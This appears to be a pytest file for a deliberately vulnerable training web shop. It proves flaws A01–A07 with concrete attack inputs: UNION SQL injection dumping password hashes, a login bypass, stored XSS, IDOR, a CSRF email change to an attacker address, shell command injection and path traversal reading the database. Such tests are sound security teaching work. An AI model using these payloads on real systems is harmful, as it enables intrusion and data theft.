"""Baseline: proves each flaw (A01-A07) IS present in the vulnerable app.

Run from the repo root (stop the running server first):
    python -m pytest tests/test_vulnerable.py -v
"""
import pytest

from app.common.seed import seed
from app.vulnerable.app import create_app


@pytest.fixture()
def client():
    seed()
    return create_app().test_client()


def login(client, username, password):
    return client.post("/login", data={"username": username, "password": password})


# ---- regression: normal behaviour works ----
def test_legitimate_login_and_search(client):
    r = login(client, "alice", "alice-demo-pw")
    assert r.status_code == 302 and "sid=" in r.headers["Set-Cookie"]
    assert b"Wireless Mouse" in client.get("/search", query_string={"q": "mouse"}).data


def test_vulnerable_build_serves_shared_storefront_stylesheet(client):
    page = client.get("/").get_data(as_text=True)
    stylesheet = client.get("/static/style.css")
    assert "VULNERABLE BUILD" in page
    assert 'href="/static/style.css"' in page
    assert stylesheet.status_code == 200 and len(stylesheet.data) < 10_000


def test_wrong_password_rejected(client):
    assert login(client, "alice", "wrong").status_code == 401


def test_user_can_view_own_order(client):
    login(client, "alice", "alice-demo-pw")
    assert client.get("/orders/1").status_code == 200


# ---- flaws present ----
def test_a01_union_sqli_leaks_password_hashes(client):
    payload = "zzz' UNION SELECT id, username, password_hash, 0 FROM users --"
    body = client.get("/search", query_string={"q": payload}).data
    assert b"scrypt:" in body or b"pbkdf2:" in body


def test_a02_login_sqli_bypasses_password(client):
    r = login(client, "admin' --", "not-the-password")
    assert r.status_code == 302


def test_a04_stored_xss_is_rendered_unescaped(client):
    login(client, "alice", "alice-demo-pw")
    client.post("/products/1/reviews", data={"rating": "5", "body": "<script>alert(1)</script>"})
    assert b"<script>alert(1)</script>" in client.get("/products/1").data


def test_a05_idor_exposes_other_customers_order(client):
    login(client, "bob", "bob-demo-pw")
    r = client.get("/orders/1")  # order 1 belongs to alice
    assert r.status_code == 200 and b"alice@example.com" in r.data


def test_a03_csrf_update_accepted_without_token(client):
    login(client, "alice", "alice-demo-pw")
    r = client.post(
        "/account/update",
        data={"email": "attacker@evil.example", "shipping_address": "Attacker St"},
        headers={"Origin": "http://evil.example"},
    )
    assert r.status_code == 302
    assert b"attacker@evil.example" in client.get("/account").data


def test_a06_command_injection_executes(client):
    r = client.get("/invoice/download", query_string={"file": "nope.pdf & echo INJECTED"})
    assert b"INJECTED" in r.data


def test_a06_path_traversal_reads_database_file(client):
    r = client.get("/invoice/download", query_string={"file": "../shop.db"})
    assert r.status_code == 200 and r.data.startswith(b"SQLite format 3")


def test_a07_cookie_has_no_protective_flags(client):
    cookie = login(client, "alice", "alice-demo-pw").headers["Set-Cookie"].lower()
    assert "httponly" not in cookie and "samesite" not in cookie
